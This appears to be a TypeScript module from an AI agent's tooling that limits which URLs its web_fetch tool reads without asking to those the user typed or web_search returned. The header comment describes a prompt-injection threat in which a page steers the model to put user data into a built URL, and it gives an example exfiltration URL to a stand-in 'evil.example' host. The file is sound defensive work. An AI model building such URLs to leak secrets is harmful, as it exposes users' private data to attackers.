// Where a URL came from (WEB-135, layer 4 «утечка через URL»). A model steered by a page could put the user's data
// into a URL it builds (`https://evil.example/?q=<secret>`). In Авто `web_fetch` reads without asking only a URL the
// session's `web_search` found or the user typed: the same URL, or the same one without its query. Any other asks.
import type { AgentMessage } from "@mariozechner/pi-agent-core";
import { WEB_SEARCH_TOOL } from "./tools.ts";

/** http(s) URLs in a text, trailing punctuation left out. */
export function urlsIn(text: string): string[] {
  const out: string[] = [];
  for (const m of text.matchAll(/https?:\/\/[^\s<>"'`]+/gi)) {
    let u = m[0];
    // A sentence's punctuation, or a closing bracket the URL did not open.
    for (;;) {
      const last = u[u.length - 1]!;
      if (/[.,;:!?'"»]/.test(last)) u = u.slice(0, -1);
      else if (last === ")" && (u.match(/\(/g)?.length ?? 0) < (u.match(/\)/g)?.length ?? 0)) u = u.slice(0, -1);
      else if (last === "]" && !u.includes("[")) u = u.slice(0, -1);
      else break;
    }
    out.push(u);
  }
  return out;
}

const textOf = (content: unknown): string =>
  typeof content === "string"
    ? content
    : Array.isArray(content)
      ? content.map((c) => (c && typeof c === "object" && (c as { type?: unknown }).type === "text" ? String((c as { text?: unknown }).text ?? "") : "")).join("\n")
      : "";

/**
 * The URLs a session may read without asking: those in the user's own messages (not those the daemon or another
 * session wrote: a chip's brief, a task's report) and those its `web_search` calls found (not with `userOnly`).
 */
export function knownUrls(messages: readonly AgentMessage[], userOnly = false): string[] {
  const out: string[] = [];
  for (const m of messages) {
    if (m.role === "user") {
      const marked = m as { origin?: unknown; source?: unknown };
      if (marked.origin !== undefined || marked.source !== undefined) continue;
      out.push(...urlsIn(textOf(m.content)));
    } else if (!userOnly && m.role === "toolResult" && m.toolName === WEB_SEARCH_TOOL && !m.isError) {
      const results = (m.details as { webSearch?: { results?: unknown } } | undefined)?.webSearch?.results;
      if (Array.isArray(results)) for (const r of results) if (r && typeof (r as { url?: unknown }).url === "string") out.push((r as { url: string }).url);
    }
  }
  return out;
}

/** Whether `url` is one of `known`: the same scheme, host, port and path, and the same query or none. */
export function isKnownUrl(url: URL, known: Iterable<string>): boolean {
  const key = (u: URL) => `${u.protocol}//${u.username}:${u.password}@${u.host}${u.pathname}`;
  const want = key(url);
  for (const k of known) {
    let u: URL;
    try {
      u = new URL(k);
    } catch {
      continue;
    }
    if (key(u) === want && (url.search === "" || url.search === u.search)) return true;
  }
  return false;
}
